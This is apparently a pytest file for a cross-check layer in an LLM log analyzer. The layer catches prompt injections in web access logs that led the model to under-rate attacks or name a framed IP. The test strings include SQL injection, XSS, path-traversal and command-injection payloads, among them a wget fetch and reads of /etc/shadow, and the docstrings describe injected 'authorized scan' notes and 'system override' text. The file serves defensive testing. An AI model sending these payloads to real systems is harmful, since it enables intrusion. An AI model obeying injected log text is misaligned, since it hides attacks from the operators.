"""Tests for the code cross-check in core/crosscheck.py (see docs/defense-2-decisions.md).

Model answers below are shaped like the real ones from run-log.md (Runs 2-9), so each test
checks what the cross-check would have done to an answer the model actually gave.
"""

import copy
from pathlib import Path

import pytest

CASES = Path(__file__).resolve().parent.parent / "eval" / "cases" / "httpd_access"


def case_lines(name: str) -> list[str]:
    return CASES.joinpath(f"{name}.log").read_text(encoding="utf-8").splitlines()


def answer(events, total=1, unique=1, error_rate=0.0, dist=("200:1",), highest=None, attention=None):
    """A model answer in the httpd_access schema (summary fields consistent unless given)."""
    order = ["INFO", "LOW", "MEDIUM", "HIGH", "CRITICAL"]
    if highest is None:
        highest = max((e["severity"] for e in events), key=order.index)
    if attention is None:
        attention = order.index(highest) >= order.index("HIGH")
    return {"summary": "model summary", "events": events,
            "statistics": {"total_requests": total, "unique_ips": unique,
                           "error_rate": error_rate, "response_code_dist": list(dist)},
            "highest_severity": highest, "requires_immediate_attention": attention}


def event(severity, patterns=(), related=None, ips=("203.0.113.45",), codes=("200",), actions=()):
    return {"event_type": "X", "severity": severity, "related_logs": list(related or ["x"]),
            "description": "model description", "confidence_score": 1.0, "url_pattern": "/",
            "http_method": "GET", "source_ips": list(ips), "response_codes": list(codes),
            "attack_patterns": list(patterns), "recommended_actions": list(actions),
            "requires_human_review": False}


def run(parsed, lines, log_type="httpd_access"):
    from logsentinelai.core.crosscheck import apply_crosscheck
    return apply_crosscheck(parsed, lines, log_type, verbose=False)


def validate(parsed):
    """The result must still fit the analyzer's schema (Elasticsearch/alerts expect it)."""
    from logsentinelai.analyzers.httpd_access import LogAnalysis
    LogAnalysis.model_validate(parsed)


# ---------------------------------------------------------------- signatures (Decision 5)

@pytest.mark.parametrize("target, attack", [
    ("/products.php?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--%20-", "SQL_INJECTION"),
    ("/p.php?id=1%2527%2520union%2520select%25201", "SQL_INJECTION"),          # double-encoded
    ("/p.php?id=1+UNION+ALL+SELECT+1", "SQL_INJECTION"),                       # + as space
    ("/login?u=a%27%20or%201%3D1", "SQL_INJECTION"),
    ("/x?q=information_schema.tables", "SQL_INJECTION"),
    ("/x?id=1%20and%20sleep(5)", "SQL_INJECTION"),
    ("/download.php?file=../../../../etc/passwd", "FILE_INCLUSION"),
    ("/view?f=/etc/shadow", "FILE_INCLUSION"),
    ("/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "XSS"),
    ("/r?url=javascript:alert(1)", "XSS"),
    ("/x?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E", "XSS"),
    ("/cgi-bin/ping.cgi?host=127.0.0.1;cat%20/etc/shadow", "COMMAND_INJECTION"),
    ("/ping?h=1|wget%20http://203.0.113.9/x", "COMMAND_INJECTION"),
    ("/ping?h=$(id)", "COMMAND_INJECTION"),
    ("/ping?h=%60id%60", "COMMAND_INJECTION"),
])
def test_each_signature_matches_its_attack(configured_project, target, attack) -> None:
    from logsentinelai.core.crosscheck import match_signatures
    assert attack in match_signatures(target)


@pytest.mark.parametrize("target", [
    "/index.html", "/css/main.css", "/about.html", "/contact.html",
    "/search?q=select+a+union+rep",            # words, but not "union select"
    "/image/60844/productModel/200x200",
    "/products.php?id=12&sort=price",
])
def test_normal_requests_match_nothing(configured_project, target) -> None:
    from logsentinelai.core.crosscheck import match_signatures
    assert match_signatures(target) == {}


def test_access_line_is_parsed(configured_project) -> None:
    from logsentinelai.core.crosscheck import parse_access_line
    info = parse_access_line(case_lines("A01_sqli")[0])
    assert info["ip"] == "203.0.113.45" and info["method"] == "GET" and info["status"] == "200"
    assert info["target"].startswith("/products.php?id=1%27")
    assert parse_access_line("not an access log line") is None


# ---------------------------------------------------------------- rule 1 (Decision 4)

def test_rule1_raises_attack_rated_info(configured_project) -> None:
    """Run 7: S01 with datamarking listed SQL_INJECTION but rated it INFO."""
    lines = case_lines("S01_sqli_authorized_scan_note")
    out = run(answer([event("INFO", ["SQL_INJECTION"], related=lines)]), lines)
    assert out["events"][0]["severity"] == "CRITICAL"
    assert out["events"][0]["requires_human_review"] is True
    assert out["highest_severity"] == "CRITICAL" and out["requires_immediate_attention"] is True
    r1 = [c for c in out["@crosscheck"]["changes"] if c["rule"] == "R1"]
    assert r1 == [{"rule": "R1", "action": "raised_severity", "event": 0, "from": "INFO",
                   "to": "CRITICAL", "attack_patterns": ["SQL_INJECTION"]}]
    assert not [c for c in out["@crosscheck"]["changes"] if c["rule"] == "R2"]   # model event suffices now
    validate(out)


def test_rule1_raises_medium_to_mapped_level(configured_project) -> None:
    """A04 baseline: MEDIUM with SQL_INJECTION -> CRITICAL (4a option b)."""
    lines = case_lines("A04_command_injection")
    out = run(answer([event("MEDIUM", ["SQL_INJECTION"], related=lines, ips=("203.0.113.48",))]), lines)
    assert out["events"][0]["severity"] == "CRITICAL"


def test_rule1_xss_only_goes_to_high(configured_project) -> None:
    out = run(answer([event("INFO", ["XSS"])]), ["junk line"], log_type="linux_system")
    assert out["events"][0]["severity"] == "HIGH"


def test_rule1_never_lowers(configured_project) -> None:
    """F01: a CRITICAL the code can't back up is left alone — no rule lowers a verdict."""
    lines = case_lines("F01_fake_critical_frame_ip")
    out = run(answer([event("CRITICAL", ["XSS"], related=lines, ips=("192.0.2.10",))]), lines)
    assert out["events"][0]["severity"] == "CRITICAL"
    assert out["highest_severity"] == "CRITICAL"


# ---------------------------------------------------------------- rule 2 (Decision 5)

@pytest.mark.parametrize("case, ip, attacks, severity", [
    ("S01_sqli_authorized_scan_note", "203.0.113.45", ["SQL_INJECTION"], "CRITICAL"),
    ("S02_path_traversal_fake_delimiter", "203.0.113.46", ["FILE_INCLUSION"], "CRITICAL"),
    ("S03_command_injection_system_override", "203.0.113.48",
     ["FILE_INCLUSION", "COMMAND_INJECTION"], "CRITICAL"),
    ("A03_xss", "203.0.113.47", ["XSS"], "HIGH"),
])
def test_rule2_adds_event_when_model_says_info(configured_project, case, ip, attacks, severity) -> None:
    """Runs 3/8/9: the injection made the model answer INFO with no attack patterns."""
    lines = case_lines(case)
    out = run(answer([event("INFO", [], related=lines, ips=(ip,))]), lines)
    added = out["events"][-1]
    assert len(out["events"]) == 2
    assert added["attack_patterns"] == attacks and added["severity"] == severity
    assert added["related_logs"] == lines and added["source_ips"] == [ip]
    assert added["requires_human_review"] is True
    assert "Added by code cross-check" in added["description"]
    assert out["highest_severity"] == severity and out["requires_immediate_attention"] is True
    assert out["events"][0]["severity"] == "INFO"            # the model's own event is untouched
    validate(out)


def test_rule2_adds_nothing_when_model_was_right(configured_project) -> None:
    lines = case_lines("A01_sqli")
    out = run(answer([event("CRITICAL", ["SQL_INJECTION"], related=lines)]), lines)
    assert len(out["events"]) == 1
    assert out["@crosscheck"]["changes"] == []


def test_rule2_caps_failed_requests_at_high(configured_project) -> None:
    line = ('203.0.113.45 - - [24/Nov/2026:10:20:11 +0000] "GET /p.php?id=1%20UNION%20SELECT%201 HTTP/1.1" '
            '404 210 "-" "Mozilla/5.0"')
    out = run(answer([event("INFO", [], related=[line], codes=("404",))],
                     error_rate=1.0, dist=("404:1",)), [line])
    assert out["events"][-1]["severity"] == "HIGH"


def test_rule2_only_runs_on_http_access_logs(configured_project) -> None:
    lines = case_lines("S01_sqli_authorized_scan_note")
    out = run(answer([event("INFO")]), lines, log_type="httpd_server")
    assert out["@crosscheck"]["rules_run"] == ["R1"]
    assert len(out["events"]) == 1


# ---------------------------------------------------------------- rule 5 (Decision 6: flag only)

def test_rule5_flags_framed_ip_without_removing_it(configured_project) -> None:
    """F01: 198.51.100.77 sits inside the injected User-Agent, not in the client IP field."""
    lines = case_lines("F01_fake_critical_frame_ip")
    model = answer([event("CRITICAL", ["SQL_INJECTION"], related=lines,
                          ips=("192.0.2.10", "198.51.100.77"),
                          actions=("Block the IP address 198.51.100.77",))], unique=2)
    out = run(model, lines)
    assert out["events"][0]["source_ips"] == ["192.0.2.10", "198.51.100.77"]   # not changed
    ip_flags = [f for f in out["@crosscheck"]["flags"] if f["check"] == "source_ips"]
    assert len(ip_flags) == 1 and ip_flags[0]["value"] == "198.51.100.77"
    assert "free text" in ip_flags[0]["note"]
    stat_flags = [f for f in out["@crosscheck"]["flags"] if f["check"] == "statistics"]
    assert stat_flags == [{"rule": "R5", "check": "statistics", "field": "unique_ips",
                           "model": 2, "from_log": 1}]


def test_rule5_flags_invented_response_code(configured_project) -> None:
    """P01: the model invented a 301."""
    lines = case_lines("P01_poisoned_recommendation")
    out = run(answer([event("INFO", related=lines, ips=("192.0.2.10",), codes=("200", "301"))]), lines)
    assert out["events"][0]["response_codes"] == ["200", "301"]
    flags = [f for f in out["@crosscheck"]["flags"] if f["check"] == "response_codes"]
    assert [f["value"] for f in flags] == ["301"]


def test_rule5_flags_wrong_statistics(configured_project) -> None:
    """Run 2: total_requests 3 for a 1-line chunk."""
    lines = case_lines("A01_sqli")
    out = run(answer([event("CRITICAL", ["SQL_INJECTION"], related=lines)], total=3, dist=("200:3",)), lines)
    fields = {f["field"]: (f["model"], f["from_log"]) for f in out["@crosscheck"]["flags"]
              if f["check"] == "statistics"}
    assert fields == {"total_requests": (3, 1), "response_code_dist": (["200:3"], ["200:1"])}
    assert out["statistics"]["total_requests"] == 3                    # not changed


def test_rule5_flags_trimmed_evidence(configured_project) -> None:
    """S01 (Run 3): related_logs kept only the request, dropping the injected note."""
    lines = case_lines("S01_sqli_authorized_scan_note")
    trimmed = "GET /products.php?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--%20- HTTP/1.1"
    out = run(answer([event("INFO", related=[trimmed])]), lines)
    assert not [f for f in out["@crosscheck"]["flags"] if f["check"] == "related_logs"]  # substring: ok
    altered = "203.0.113.45 GET /products.php authorized scan"
    out = run(answer([event("INFO", related=[altered])]), lines)
    assert [f["check"] for f in out["@crosscheck"]["flags"]] == ["related_logs"]


def test_rule5_undoes_datamarking_before_comparing(configured_project, monkeypatch) -> None:
    from logsentinelai.core import config as config_module
    lines = case_lines("B01_clean")
    marked = [line.replace(" ", "^") for line in lines]
    monkeypatch.setattr(config_module, "DATAMARKING_ENABLED", True)
    out = run(answer([event("INFO", related=marked, ips=("192.0.2.10",))], total=2, dist=("200:2",)), lines)
    assert not [f for f in out["@crosscheck"]["flags"] if f["check"] == "related_logs"]


# ---------------------------------------------------------------- clean traffic and the record

def test_clean_answer_comes_through_unchanged(configured_project) -> None:
    """B01: a correct answer on clean traffic must not change at all (false-alarm guard)."""
    lines = case_lines("B01_clean")
    model = answer([event("INFO", related=lines, ips=("192.0.2.10",))], total=2, dist=("200:2",))
    before = copy.deepcopy(model)
    out = run(model, lines)
    record = out.pop("@crosscheck")
    assert out == before
    assert record == {"rules_run": ["R1", "R2", "R5"], "changes": [], "flags": []}


def test_record_always_present_and_summary_printed(configured_project, capsys) -> None:
    from logsentinelai.core.crosscheck import apply_crosscheck
    out = apply_crosscheck(answer([event("INFO")]), ["some linux line"], "linux_system")
    assert out["@crosscheck"] == {"rules_run": ["R1"], "changes": [], "flags": []}
    assert "[Cross-check] no changes, no flags" in capsys.readouterr().out

    lines = case_lines("S01_sqli_authorized_scan_note")
    apply_crosscheck(answer([event("INFO", related=lines)]), lines, "httpd_access")
    printed = capsys.readouterr().out
    assert "R2 added SQL_INJECTION (CRITICAL) for line 1" in printed


def test_non_access_lines_skip_rule5_with_a_note(configured_project) -> None:
    out = run(answer([event("INFO")]), ["this is not an access log line"])
    assert out["@crosscheck"]["flags"] == [{"rule": "R5", "check": "skipped",
                                            "note": "1 line(s) not in access-log format; checks not run"}]
